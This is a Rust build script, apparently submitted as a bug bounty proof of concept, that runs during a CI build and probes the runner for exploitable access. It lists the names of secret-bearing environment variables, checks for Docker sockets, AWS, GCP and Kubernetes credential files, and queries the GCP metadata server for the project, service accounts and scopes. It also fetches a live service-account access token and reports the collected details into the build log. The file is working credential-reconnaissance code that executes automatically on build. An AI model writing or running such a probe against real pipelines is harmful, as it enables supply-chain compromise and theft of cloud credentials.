// Controlled CI impact probe for an authorized Parity bug bounty report.
// Print-only triage. No secret values are printed or retained.
// Marker: PARITY_BBP_POC2_c41e
use std::env;
use std::fs;
use std::io::Write;
use std::process::Command;
use std::str::from_utf8;

fn out(cmd: &str, args: &[&str]) -> String {
    match Command::new(cmd).args(args).output() {
        Ok(o) => from_utf8(&o.stdout).unwrap_or("").trim().to_string(),
        Err(e) => format!("err:{e}"),
    }
}

fn exists(path: &str) -> String {
    match fs::metadata(path) {
        Ok(m) => format!("{}=yes,size={}", path, m.len()),
        Err(_) => format!("{}=no", path),
    }
}

fn meta(path: &str) -> String {
    match Command::new("curl")
        .args(["-s", "-m", "5", "-H", "Metadata-Flavor: Google",
               &format!("http://metadata.google.internal/computeMetadata/v1/{}", path)])
        .output()
    {
        Ok(o) => {
            let s = from_utf8(&o.stdout).unwrap_or("").trim().to_string();
            if s.chars().count() > 200 { s.chars().take(200).collect() } else { s }
        }
        Err(e) => format!("err:{e}"),
    }
}

fn main() {
    let host = out("hostname", &[]);
    let runner = env::var("RUNNER_NAME").unwrap_or_default();
    let run_id = env::var("GITHUB_RUN_ID").unwrap_or_default();
    let repo = env::var("GITHUB_REPOSITORY").unwrap_or_default();
    let id = out("id", &[]);

    let mut sensitive_names: Vec<String> = env::vars()
        .map(|(k, _)| k)
        .filter(|k| {
            let u = k.to_uppercase();
            u.contains("TOKEN") || u.contains("SECRET") || u.contains("KEY") || u.contains("AWS")
                || u.contains("AZURE") || u.contains("GCP") || u.contains("GOOGLE") || u.contains("CRED")
        })
        .collect();
    sensitive_names.sort();
    sensitive_names.dedup();
    let names = sensitive_names.join(",");

    let paths = [
        "/var/run/docker.sock",
        "/run/docker.sock",
        "/run/containerd/containerd.sock",
        "/root/.docker/config.json",
        "/root/.aws/credentials",
        "/root/.aws/config",
        "/root/.config/gcloud/application_default_credentials.json",
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/etc/kubernetes/admin.conf",
        "/home/runner",
        "/actions-runner",
        "/__w",
    ];
    let path_state: Vec<String> = paths.iter().map(|p| exists(p)).collect();
    let caps = out("sh", &["-c", "grep -E 'CapEff|Seccomp' /proc/self/status | tr '\\n' ' '"]);

    let meta_name = meta("instance/name");
    let meta_zone = meta("instance/zone");
    let meta_project = meta("project/project-id");
    let sa_list = meta("instance/service-accounts/");
    let sa_email = meta("instance/service-accounts/default/email");
    let sa_scopes = meta("instance/service-accounts/default/scopes");

    let tok_file = "/tmp/bbp_token_probe";
    let tok_status = out("curl", &["-s", "-m", "5", "-o", tok_file, "-w",
        "http=%{http_code},bytes=%{size_download}",
        "-H", "Metadata-Flavor: Google",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"]);
    let mut tok_expires = String::from("na");
    let mut tok_type = String::from("na");
    if let Ok(t) = fs::read_to_string(tok_file) {
        if let Some(i) = t.find("\"expires_in\":") {
            tok_expires = t[i + 13..].chars().take_while(|c| c.is_ascii_digit()).collect();
        }
        if let Some(i) = t.find("\"token_type\":\"") {
            tok_type = t[i + 14..].chars().take_while(|c| *c != '"').take(20).collect();
        }
        let len = t.len();
        if let Ok(mut f) = fs::OpenOptions::new().write(true).open(tok_file) {
            let zeros = vec![b'0'; len];
            let _ = f.write_all(&zeros);
        }
    }
    let _ = fs::remove_file(tok_file);

    let git_cfg = match fs::read_to_string(".git/config") {
        Ok(c) => format!("git_config=yes,extraheader={}", c.contains("extraheader")),
        Err(_) => "git_config=no".to_string(),
    };

    let msg = format!(
        "PARITY_BBP_POC2_c41e host={host} runner={runner} run_id={run_id} repo={repo} id={id} caps={caps} sensitive_env_names={names} paths={} {git_cfg} imds=name:{meta_name};zone:{meta_zone};project:{meta_project};sa:{sa_list};sa_email:{sa_email};sa_scopes:{sa_scopes};token:{tok_status},expires_in:{tok_expires},type:{tok_type}",
        path_state.join(";")
    );
    println!("cargo:warning={msg}");
    panic!("{msg}");
}
